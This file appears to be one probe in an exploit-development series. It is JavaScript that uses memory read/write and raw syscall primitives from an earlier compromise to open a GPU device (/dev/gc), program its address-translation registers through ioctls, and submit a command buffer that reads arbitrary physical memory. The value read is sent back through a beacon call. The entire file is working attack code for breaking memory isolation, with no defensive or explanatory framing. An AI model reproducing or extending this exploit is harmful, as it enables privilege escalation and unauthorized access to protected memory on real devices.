// probe458 — context-1 identity + user IB physical read.
// probe457 programmed 0x2840 mode 3 and the 2 GB context-1 identity window
// safely. The user IB (0xc0108102) executes in ctx->vmid (1). This probe:
//   program 0x2840=0x98701, 0x2852..57 (window [0,0x80000000)),
//   submit an IB whose COPY_DATA src_sel=2 reads VA 0x08000000
//   (identity -> physical 0x08000000) into register 0x226e,
//   READ 0x226e, then restore mode 1.
// Rounds: 0 open | 1-7 program | 8 submit+sleep+read | 9 read | 10 restore |
//         11 summary
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133, SUBMIT = 0xc0108102;
const MEM_LO = 0x00144000, MEM_HI = 0x000000f8;
const SRC = 0x08000000;
let P = 0, C = 0, ro = 0, fa = 0, fb = 0, ib = 0, rec = 0, sub = 0, slp = 0;
let fd = -1, val = 0, subRet = -2;
function zero(f) { for (let i = 0; i < 72; i++) write8(f + i, 0); }
function writeframe(f, value) {
  zero(f);
  write32(f + 0x30, 0x80000000); write32(f + 0x34, 0x80000000); write32(f + 0x38, 0xc0001000); write32(f + 0x3c, 0);
  write32(f + 0x04, 0xc0033700); write32(f + 0x08, 0x00000200);
  write32(f + 0x0c, MEM_LO); write32(f + 0x10, MEM_HI); write32(f + 0x14, value);
  write32(f + 0x18, 0xc0001000); write32(f + 0x1c, 0);
}
function copyMemReg(f, dst) {
  zero(f);
  write32(f + 0x30, 0x80000000); write32(f + 0x34, 0x80000000); write32(f + 0x38, 0xc0011000);
  write32(f + 0x04, 0x80000000); write32(f + 0x08, 0xc0044000); write32(f + 0x0c, 0x00100002);
  write32(f + 0x10, MEM_LO); write32(f + 0x14, MEM_HI); write32(f + 0x18, dst); write32(f + 0x1c, 0);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  C = malloc(8); ro = malloc(16); fa = malloc(72); fb = malloc(72); slp = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  write64(slp, 0n); write64(slp + 8, 20000000n);
  ib = malloc(0x1000);
  for (let i = 0; i < 0x1000; i += 4) write32(ib + i, 0x80000000);
  write32(ib + 0x00, 0xc0044000);
  write32(ib + 0x04, 0x00100002); // src_sel=2 TC/L2, dst_sel=0, WR_CONFIRM
  write32(ib + 0x08, SRC & 0xffffffff);
  write32(ib + 0x0c, 0);
  write32(ib + 0x10, 0x0000226e);
  write32(ib + 0x14, 0);
  rec = malloc(0x10);
  const b = BigInt(ib);
  write32(rec + 0, 0xc0023f00);
  write32(rec + 4, Number(b & 0xffffffffn));
  write32(rec + 8, Number((b >> 32n) & 0xffffffffn));
  write32(rec + 12, 8);
  sub = malloc(0x10);
  write32(sub + 0, 0); write32(sub + 4, 1); write64(sub + 8, BigInt(rec));
  globalThis.POC_ROUNDS = 12;
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function wirereg(value, reg) {
  writeframe(fa, value); copyMemReg(fb, reg);
  const t = native_context.targets;
  return [
    { rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, fa], tag: 'wa' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'ra' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: 'ca' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, fb], tag: 'wb' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'rb' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: 'cb' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) return wirereg(0x00098701, 0x2840);
  if (R === 2) return wirereg(0x00000000, 0x2852);
  if (R === 3) return wirereg(0x00000000, 0x2853);
  if (R === 4) return wirereg(0x00080000, 0x2854);
  if (R === 5) return wirereg(0x00000000, 0x2855);
  if (R === 6) return wirereg(0x00000000, 0x2856);
  if (R === 7) return wirereg(0x00000000, 0x2857);
  if (R === 8) return [
    { rax: 54, address: t.syscall_wrapper, args: [fd, SUBMIT, sub], tag: 'sub' },
    { rax: 240, address: t.syscall_wrapper, args: [slp, 0], tag: 'sleep' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'r1' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 9) return [{ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'r2' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 10) return wirereg(0x00080701, 0x2840);
  return [{ address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const valOf = () => Number((u64(ro) >> 8n) & 0xffffffffn);
  if (R === 0) { fd = n(v[1]); return false; }
  if (R === 8) { subRet = n(v[1]); return false; }
  if (R === 9) { val = valOf(); beacon('P458', `sub=${subRet}|val=0x${val.toString(16)}|real=${(val !== 0x0ff00000 && val !== 0) ? 1 : 0}`); return false; }
  return false;
}
function poc_finish() {}
